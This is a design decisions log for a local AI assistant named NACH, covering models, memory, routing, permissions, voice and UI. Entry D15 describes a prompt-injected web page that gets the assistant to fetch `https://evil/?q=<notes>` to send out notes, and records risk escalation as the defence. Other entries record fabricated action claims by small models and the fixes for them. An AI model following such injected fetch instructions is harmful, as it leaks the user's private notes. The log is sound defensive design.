# Decisions

Newest at the bottom. Each entry gives the decision, why, and what would change it.

### D1: Python 3.12 + asyncio core, static HUD (2026-10-05)
The local AI tooling (whisper.cpp wrappers, Playwright, macOS CLIs) is strongest in Python, and asyncio fits a
streaming, event-driven runtime. The HUD will be a static ES-module client with no build step, so the frontend
can't accumulate logic and stays a client. *Revisit if* the HUD needs a component framework to stay maintainable.

### D2: Ollama as the default runtime, behind two adapters (2026-10-05)
The user chose Ollama. Its OpenAI-compatible endpoint **ignores `num_ctx`**: models ran at 4096 tokens regardless.
It also can't report resident models, so NACH uses Ollama's native API through a dedicated `ollama` adapter. The
generic `openai` adapter remains for LM Studio, mlx_lm.server, llama-server and cloud APIs. *Revisit if* Ollama's
compatibility layer gains these features.

### D3: Qwen 3.5 family for 16 GB (2026-10-05)
`qwen3.5:4b` (fast) and `qwen3.5:9b` (general, and reasoning with thinking on) both support tools, vision and
thinking with a 256K native context, and they fit the 16 GB M5. Sharing the 9B weights between general and
reasoning means switching modes costs no RAM. The embedding model is `qwen3-embedding:0.6b`. *Revisit* when newer
small models appear. The choice is config only.

### D4: Router policy `require` ranks rather than excludes (2026-10-05)
Found in a live run: the reasoning policy required the `reasoning` cap, so the route had a single candidate. When
that model rejected thinking mode, the request failed. Now required-cap models rank first and every model with the
hard caps stays on as a fallback.

### D5: Free RAM = kernel memorystatus level + resident models (2026-10-05)
Summing `vm_stat` pages reported 3 GB free while 7 GB were wired by an idle Ollama model. The router now uses
`kern.memorystatus_level`, the kernel's own pressure signal, and counts models the runtime holds as reclaimable.

### D6: Intent is hybrid (2026-10-05)
Heuristics are free and decisive for clear cases (images, code, small talk). A structured-output call to the fast
model handles ambiguous requests at about 1–2 s on a 7B. Hard heuristic signals (attached image, explicit urgency)
override the model's classification.

### D7: One SQLite file, subsystem-owned tables (2026-10-05)
`~/.nach/nach.db` in WAL mode, with one shared connection on the event-loop thread. Writes are tiny. *Revisit* with a
writer thread if profiling shows the event loop stalling.

### D8: Memory is SQLite + numpy + FTS5, not a vector database (2026-10-05)
Brute-force cosine over float32 BLOBs is exact and adds no service. It's fine up to roughly 100k memories (marked `ponytail:`
in `memory.py`). FTS5 covers names and exact terms that embeddings blur, and keeps recall working when the embedder is
down. *Revisit* if the memory count or recall latency grows past what a linear scan can handle.

### D9: Thresholds calibrated on qwen3-embedding (2026-10-05)
Measured with the query instruction:
- paraphrases ("prefers dark mode" / "likes dark themes") score about 0.86,
- related but distinct facts score about 0.63,
- irrelevant queries top out at about 0.38.

So dedupe is set at 0.85 and recall needs at least 0.5. The instruction prefix noticeably improved separation ("who is priya": 0.69 vs 0.27 for the next match).

### D10: Extraction on the 4B, plus deterministic guards (2026-10-05)
On a 6-case labelled set the 4B and 9B both scored 4/6, with the 9B about 2.8× slower and needing about 6 GB more resident memory.
Both models failed to split "my colleague Arjun is reviewing … this week" into a durable entity and a temporary
episode, and the 4B labelled a physio/knee note "personal". So the 4B stays, with two guards: a relationship regex that
creates durable entities, and a privacy floor that forces health, money and intimacy terms to sensitive. The floor applies only to
model output, never to text a human writes in the vault.

### D11: Capture gate, background capture, standing preferences (2026-10-05)
- **Capture gate.** The first gate keyed on intent complexity and skipped "my colleague Arjun…" because the classifier rated it 0.0. Whether a message is worth remembering has nothing to do with how complex it is. The gate now keys on self-disclosure and statements versus questions and commands.
- **Background capture.** Capture runs in the background so the reply isn't delayed. `run()` and the CLI drain it.
- **Standing preferences.** These ride along with every prompt, because "5 miles?" doesn't embed near "metric units" (similarity below 0.5) even though the preference obviously applies.

### D12: Obsidian sync via managed blocks and native block ids (2026-10-05)
The alternatives were rewriting whole files, which would clobber the human's text, or keeping a separate sidecar, which isn't portable.
Managed blocks keep NACH's writes fenced, and `^m-<id>` block ids are native Obsidian syntax. They make line-level reconciliation
possible: an edit updates the memory, a deletion archives it, and an addition creates one, with the human always winning. Sensitive memories never leave
the database. `Knowledge/` is read-only for NACH.

### D13: Thinking needs a budget and a deadline (2026-10-05)
Found live: the classifier labelled "what's 30 degrees in my preferred units?" as `reasoning` at complexity 0.1. The reasoning policy
then put the thinking 9B first, and it thought silently for more than 5 minutes. Fixes:
- policies take a `min_complexity`,
- each model call has a `max_seconds` deadline applied to every chunk wait (never across a `yield`, to avoid cancel-scope bugs in async generators),
- thinking models have a `think_budget`; overrunning it falls through to the next candidate without a cooldown,
- `model.thinking` progress events give UIs something to show.

Measured: 9B ≈ 15 tok/s, 4B ≈ 28–36 tok/s, prefill ≈ 800 tok/s, and a model swap costs about 3 s, which led to `resident_bonus`.
A genuinely hard reasoning question took 140 s on the 9B (about 2,000 thinking tokens). M8 should try thinking on the 4B instead.

### D14: One choke point, and level 4 means "inside an approved plan" (2026-10-05)
`ToolRunner` is the only caller of `Tool.run`, and it always goes through `Permissions.authorize`. Tests prove a denied
level-5 tool never runs. Level 4 has no meaning outside a workflow, so a plan is shown once and approving it grants its
tools for that request only. The alternative, a prompt for every step, makes multi-step work unusable. Level 5 still prompts on every
call. Non-interactive channels never prompt. They need pre-approved workflows, which M6 scheduling will create.

### D15: Path- and argument-dependent risk (2026-10-05)
A static level per tool is too coarse. Writing a new file in the workspace is harmless, while overwriting `~/.zshrc` is not.
Tools can declare `risk_for(args)`, which can only *raise* their level. Web GETs escalate on local-network targets and long
query strings, because a prompt-injected page asking NACH to fetch `https://evil/?q=<notes>` is a real exfiltration path.

### D16: Secrets via `security -i`, stored base64 (2026-10-05)
Passing `-w value` in argv exposes the secret to any process reading the process table. Commands fed through `security -i` on stdin
don't. `security -w` returns non-ASCII values as hex, which can't be told apart from a hex-string secret, so values are stored as
`b64:<base64>`. A live Keychain round-trip test asserts the value never appears in `ps`.

### D17: Planner robustness with small models (2026-10-05)
These fixes come from live runs on qwen3.5 4B and 9B:
- **Ids.** Model-invented step ids were duplicated, so NACH assigns them and dependencies are earlier step numbers.
- **Answer steps.** Plans added "tell the user…" steps that checks then failed for lack of tool evidence. These are pruned, because synthesis answers.
- **Replanning.** Full replans redid finished work under new wording, so failures are repaired locally with 1–2 replacement steps.
- **Pedantic criteria.** Success criteria invented requirements ("filename with hyphens"), so the prompts demand outcome-based criteria and a substance-only check.
- **Skipped tools.** The 4B sometimes describes an action instead of calling the tool, so scoped agents get one nudge.
- **Speed.** Steps run at complexity 0.3, which means the fast model, and agent replies are capped at 700 tokens.

The same request went from 262 s with two replans to 44 s with none.

### D18: Stable system prompt, per-request context in the user turn (2026-10-05)
The clock and recalled memories change on every request. In the system prompt, which comes before the tool schemas in the template, they broke
Ollama's prefix cache for about 1,300 tokens of tool definitions on every call. They now live in a `[context]` block
in the user message.

### D19: NACH_HOME relocates everything (2026-10-05)
The workspace and plugin dir defaulted to absolute `~/.nach/...`. Under `NACH_HOME`, tests would have written to the real
workspace and loaded the real plugins. Both now derive from the home directory unless set explicitly.

### D20: Plain chat is only for small talk and questions (2026-10-05)
Found live: "now quit Calculator" was classified as low-complexity conversation and went down the tool-less chat path. The
model answered "Quit command executed", a fabricated action. Instructions and statements now always take the tool loop. Only
small talk and questions (a wh-word or auxiliary verb first, or a trailing `?`) skip tools. The unbacked-claim detector now also catches
passive and impersonal phrasings ("command executed", "has been closed"), and corrects answers on both paths.

### D21: Shell risk is decided by a pure classifier, not the model (2026-10-05)
Models write `cd ~/proj && uv run pytest`, so `cd` is modelled: it changes the directory that later segments are judged in.
Anything unanalysable (command substitution) or unknown is level 3. Trusted dirs for builds and tests are `~/Downloads/Projects`, as the user chose.
A recovery fix came out of this too: a *successful* level-2+ side effect clears the blocked-failure memory. Rerunning tests after
editing code isn't a blind repeat.

### D22: Deterministic project facts beat prompting (2026-10-05)
Asked to "run the unit tests", the 9B guessed `tests/unit` once and invented `scripts/run_unit_tests.sh` another time, even with an
"investigate first" instruction. `project_info` reads the project's own markers and returns the exact command
(`uv run pytest -q -m "not live"` here). After that the request ran first time: 133 passed, reported accurately.

### D23: The browser drives refs from a cached snapshot (2026-10-05)
Selectors invented by a model are brittle, and risk has to be judged before a click happens. Refs from the last snapshot give both:
risk functions read the cached element label and type synchronously, and actions target `[data-nach-ref]`. Credentials
and payment fields are level 5, so NACH never types into them, whatever the request.

### D24: Side effects nobody asked for are offered, not done (2026-10-05)
Found live: asked to summarise a page, the 4B also saved a vault note at level 2, which runs automatically. Proactivity means suggesting the
next action. Silently doing extra writes isn't proactivity. The prompt says so, and a level-2 automatic write is still logged in the audit.

### D25: Voice engines measured, then chosen (2026-10-05)
Measured on this Mac:
- piper: 0.67 s for 5.5 s of audio.
- whisper-cli: 1.1 s per utterance.
- whisper-server: 0.6 s warm.

So the server is the default and the CLI is the fallback. whisper's initial `prompt` did **not** fix "NACH" being heard as Knack/Nack, and once
it dropped the word entirely. Wake detection is therefore a variant list plus a similarity check limited to the first one or two words and 3–5 letter tokens,
so "nachos" doesn't count. Piper writing to stdout failed on multi-sentence text because it seeks back to patch the header, so it writes to a temp file.

### D26: Voice latency (2026-10-05)
The first spoken answer took 10.3 s:
- cold model loads,
- an intent model call,
- tool-path overhead (embedding-based tool selection, then prefill of the tool schemas).

Fixes:
- warm-up at session start,
- heuristic-only intent on the voice channel,
- the direct path for spoken questions without tool signals,
- pre-computed tool embeddings.

Warm first audio is now 1.2–1.9 s after STT.

### D27: Perception is deterministic when the user refers to the screen (2026-10-05)
Found live: asked "what's on my screen?", the model guessed from the frontmost-app name. After prompting, the 9B still skipped
`screen_describe` on one run in two and invented "a terminal with a git push prompt". Leaving perception to the model's discretion
produced fabrications. Now Core performs the look itself, through the ToolRunner (permissions, deny-list, audit), before the model answers. Two consecutive runs were both accurate.

### D28: Never touch files the user points at; redact what is recorded, not what is answered (2026-10-05)
Found live: an invoice image was classified "sensitive", and the redaction step *deleted the user's file* and answered nothing.
That was a scratch fixture, so nothing real was lost. Now `analyze(owned=…)` can only delete NACH's own captures. A sensitive file the user asked about is answered in full, while
the ring buffer, events and trace keep only a redacted record.

### D29: Routing refined: instructions act; statements, questions and grief talk (2026-10-05)
D20 sent every statement to the tool loop. Live, "my build passed on the first try" made the 4B fish around with shell commands, and
"my dog died this morning" made it attempt `memory_forget`, which the permission layer blocked. Now:
- request phrases or action verbs anywhere in the text ("I need you to open Safari") → tools;
- questions, small talk, first-person statements and the new *serious* mode → plain chat;
- the classifier can still demand tools.

### D30: History records what was done; scheduling is idempotent (2026-10-05)
Found live: right after "remind me in 2 minutes to check the oven", the request "every weekday at 9 summarise my notes" made the 4B re-run
the previous turn's `reminder_set`, creating a duplicate reminder. Two fixes:
- the assistant turn in history now ends with `[actions completed for that request: …]`;
- `Scheduler.create` returns an identical active job instead of creating a second.

### D31: The DB is the daemon's IPC (2026-10-05)
CLI processes create jobs and post events (`event_inbox`). The daemon polls every second. That avoids sockets, a protocol and a second
failure mode, and work queued while the daemon is down survives (catch-up rules apply). The M7 server hosts the same `Daemon` object in-process.

### D32: Proactivity offers by default (2026-10-05)
The default handler for documents in Downloads *offers* a summary rather than reading files unprompted. Acting automatically needs a
handler with `mode = "act"` and an explicit tool grant. Measured live: a PDF produced one offer, 20 junk files produced zero notifications
(all ignored with a traced reason, score 0.35 < 0.45), and an urgent build failure cut through.

### D33: One process serves the HUD and runs the daemon (2026-10-05)
`nach serve` hosts the `Daemon` in its lifespan, and the launchd agent runs `serve`. One process means one Core: one set of loaded models,
one permission state, and a single place where prompts appear. `daemon run` remains for headless use. Re-installing the agent waits for
`launchctl bootout` to finish, because bootstrapping straight after it fails with EIO. That was seen live.

### D34: Token pairing, not accounts (2026-10-05)
A single user on a LAN needs no account system. A 0600 token is exchanged once for an HttpOnly SameSite=Strict cookie, either by QR on the phone
or by `nach serve` opening `/pair?t=` on the Mac. Auth is rate-limited, WebSocket origins are checked and there is no CORS, so a web page open in another tab
can't drive NACH. Plain HTTP on the LAN means the phone gets everything except the microphone. Phone voice needs HTTPS, which is deferred.

### D35: Permission prompts go to every paired client; first answer wins (2026-10-05)
The Mac and the phone both see a pending prompt. A timeout or no connected clients means deny, never allow. A web confirmer that
can't reach anyone must behave like a user who said no.

### D36: Requests outlive the socket that started them (2026-10-05)
Found live: closing the HUD tab mid-request cancelled the chat task. The request stayed "running" in the trace forever. Chats are now
independent tasks whose sends ignore a closed socket, and the HUD restores answers from `/api/requests`. `Core.stream` also records
`request.failed: cancelled` on cancellation, so its "exactly one done|failed" promise holds.

### D37: The HUD is a dictionary page (2026-10-05)
The user picked "Lexicon Page" from the impeccable decision rounds. Requests are headword entries with apparatus (time, intent, model,
duration), numbered senses and errata. Live state lives in numbered plates, and amber marks only "now" and the primary action. A finish
reviewer checked it against the direction contract in two rounds. Its rules are recorded in `DESIGN.md`.

### D38: The HUD is rebuilt as a React app (2026-10-06)
The user rejected the Lexicon HUD: it read like a document, had no sense of life, and was cramped. The rebuild needed a
live WebGL presence, streaming state, sheets, a palette and accessible primitives — past what hand-rolled DOM code keeps
maintainable. React + Vite + Motion (user's choice) with Tailwind v4 tokens; no router, no state library, no markdown library.
The build is committed (`hud/`) so the Python server never needs Node. JS budget ≤ 200 KB gzipped (158 KB at ship).

### D39: The Living Core: motion is state (2026-10-06)
One presence, many states, derived purely from Core's events (`coreState.deriveMode`). Idle is quiet, work is energetic,
"needs you" turns restrained amber, errors flicker briefly and return to calm. The Core is generative geometry, not a video or
a raster, so it can react to real loudness and tool activity. Reduced motion holds a still frame per state. The design came
from image concepts the user chose (comp-led build; measured against the approved comp at 75% hero / 77% desktop).

### D40: A denial is one decision, not a rule (2026-10-06)
Found live while testing the HUD's consent flow: after one denied write, the 4B model refused every later file action in the
session ("I cannot write outside the workspace"), copying its own earlier refusals from history — the permission prompt never
appeared again. The tools note now says a denial covers only that request, that outside-the-workspace only means the user is
asked first, and that earlier replies are not the authority on what NACH can do; its current tools are. M8 adds an eval for it.
